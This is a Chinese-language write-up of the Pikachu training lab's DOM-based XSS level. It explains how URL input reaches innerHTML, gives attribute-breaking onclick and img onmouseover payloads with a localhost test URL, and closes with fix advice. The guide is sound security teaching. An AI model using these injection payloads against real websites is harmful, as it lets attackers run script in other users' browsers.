# DOM 型 XSS-X（URL 传参）

- **原理**：前端 JS 从 URL 参数读出数据，用 `innerHTML` 拼进页面，未做转义，浏览器把输入当成 HTML 解析执行。payload 不发给后端，是前端自己拼 HTML 造成的漏洞。
- **条件**：存在 Source（数据入口 `location.search`）和危险 Sink（`innerHTML` 字符串拼接），两者之间无过滤或转义。
- **适用场景**：前端 JS 动态拼接链接、提示文本、卡片内容；与反射型（URL 参数经服务器反射）、存储型（payload 入库）并列，是第三类 XSS。

## 题目信息

- **分类**：Pikachu → Cross-Site Scripting → DOM 型 XSS-X
- **页面**：XSS 分组里从 URL `?text=` 取参数、显示「就让往事都随风」的那一题；输入框 + `click me!` 版本见 [pk-xss-5](pk-xss-5.md)
- **题目位置**：`vul/dom/domxss.php`（本人本地 Pikachu 环境路径）
- **目标**：构造带 payload 的 URL，页面渲染后触发 `alert('xss')`，证明存在 DOM 型 XSS。

## 源码逐行解析

本关核心就四行 JS：

```javascript
var str = window.location.search;
var txss = decodeURIComponent(str.split("text=")[1]);
var xss = txss.replace(/\+/g, ' ');
document.getElementById("dom").innerHTML = "<a href='"+xss+"'>就让往事都随风,都随风吧</a>";
```

逐行拆开：

1. `window.location.search` 取 URL 问号后面那一串。访问 `?text=abc` 时，`str` 就是 `text=abc`。
2. `str.split("text=")[1]` 以 `text=` 切开取后面一段，即我们传入的内容；`decodeURIComponent` 做 URL 解码，编码过的字符在这里还原。
3. `txss.replace(/\+/g, ' ')` 只做一件事：把所有 `+` 换成空格。**其余符号（单引号、`<`、`>`）全都不删除、不转义，原样保留。**
4. 最后一行是漏洞点：`innerHTML` 会把内容当 HTML 解析而非纯文本。拼接结构是——

```html
<a href='固定前缀' + 我们可控的xss + '>就让往事都随风,都随风吧</a>
```

也就是：

```html
<a href='【我们输入的内容】'>就让往事都随风,都随风吧</a>
```

我们可控的内容被夹在 `href=' '` 这对单引号中间。

## 漏洞原理

HTML 规则：浏览器读到 `'` 就认为 `href` 属性值结束。所以主动输入一个 `'` 提前关闭属性，再自己追加新属性（如 `onclick`），就能让输入从「属性值」变成「属性代码」。

### payload 一：onclick 点击触发

```
' onclick="alert('xss')">
```

拼进去后的真实 HTML：

```html
<a href='' onclick="alert('xss')">就让往事都随风,都随风吧</a>
```

分步拆解：

1. 模板自带 `href='`；
2. 我们的第一个 `'` 让浏览器认为 `href` 结束，`href` 值变空；
3. 接着 `onclick="alert('xss')"` 是一个全新的 HTML 属性，点击 `a` 标签即执行 `alert('xss')`；
4. 末尾 `>` 收掉 `<a>` 标签头；
5. 页面自带文字与 `</a>` 正常闭合。

访问示例：

```
http://127.0.0.1/pikachu/vul/dom/domxss.php?text=' onclick="alert('xss')">
```

打开页面点那段文字，弹窗出现即成功。

### payload 二：img 标签悬浮触发

```
'><img src="#" onmouseover="alert('xss')">
```

拼接结果：

```html
<a href=''><img src="#" onmouseover="alert('xss')">'>就让往事都随风,都随风吧</a>
```

分步拆解：

1. `'` 闭合 `href` 的单引号；
2. `>` 把 `<a href=''>` 这个标签头闭合；
3. `<img ...>` 新建一个图片标签，`onmouseover` 表示鼠标移上去就执行弹窗；
4. `src="#"` 是无效地址，图片加载失败无妨，事件照样生效。

这个不用点击，鼠标悬停就弹。

## 验证标准

页面弹出写着 `xss` 的提示框，代表 JS 被浏览器执行，DOM 型 XSS 利用成功。

## 踩坑记录

1. **分清 JS 引号和 HTML 引号**：`replace(/\+/g, ' ')` 里的单引号只是 JS 字符串标记，不是包裹 `href` 的那个单引号，与攻击用的 `'` 无关。
2. **看清属性是单引号还是双引号包裹**：代码是 `href='`，就用 `'` 闭合；若是 `href="`，必须改用 `"`。
3. **这是 DOM 型**：数据只在浏览器里被 JS 读取拼接，不发给服务器。抓包看后端返回的原始源码，里面本来就没有 payload，是浏览器后续拼出来的。
4. **只过滤了 `+`**：本题 `replace` 只处理 `+` 号，所以单引号、尖括号可直接用；若目标另有过滤，payload 需相应变形。
5. **中文全角引号无效**：输入法打出的 `' '` 浏览器不认，必须英文半角 `'`。

## 修复思路

- 用 `textContent` 代替 `innerHTML`（只当文本，不解析标签）；
- 对进入 `innerHTML` 的数据做 HTML 实体转义；
- 用安全的 DOM API（如 `createElement` + `textContent`）替代字符串拼接。

- **Flag**：`________`
